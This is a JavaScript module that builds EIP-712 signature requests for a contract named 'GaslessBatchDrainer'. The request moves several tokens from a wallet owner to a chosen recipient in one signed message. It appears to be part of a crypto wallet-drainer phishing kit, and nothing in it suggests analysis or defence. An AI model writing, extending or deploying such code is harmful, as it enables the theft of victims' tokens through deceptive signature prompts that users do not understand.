import { MaxUint256 } from 'ethers';

export const GASLESS_BATCH_TYPES = {
  TokenAmount: [
    { name: 'token', type: 'address' },
    { name: 'amount', type: 'uint256' },
  ],
  BatchTransfer: [
    { name: 'owner', type: 'address' },
    { name: 'recipient', type: 'address' },
    { name: 'tokens', type: 'TokenAmount[]' },
    { name: 'nonce', type: 'uint256' },
    { name: 'deadline', type: 'uint256' },
  ],
};

export function gaslessBatchTypedData(chainId, contractAddress, owner, recipient, tokens, amounts, nonce) {
  const deadline = Math.floor(Date.now() / 1000) + 3600;
  const tokenList = tokens.map((t, i) => ({ token: t, amount: (amounts[i] || 0).toString() }));
  return {
    domain: {
      name: 'GaslessBatchDrainer',
      version: '1',
      chainId,
      verifyingContract: contractAddress,
    },
    types: GASLESS_BATCH_TYPES,
    primaryType: 'BatchTransfer',
    message: {
      owner,
      recipient,
      tokens: tokenList,
      nonce: String(nonce),
      deadline: String(deadline),
    },
    deadline,
  };
}
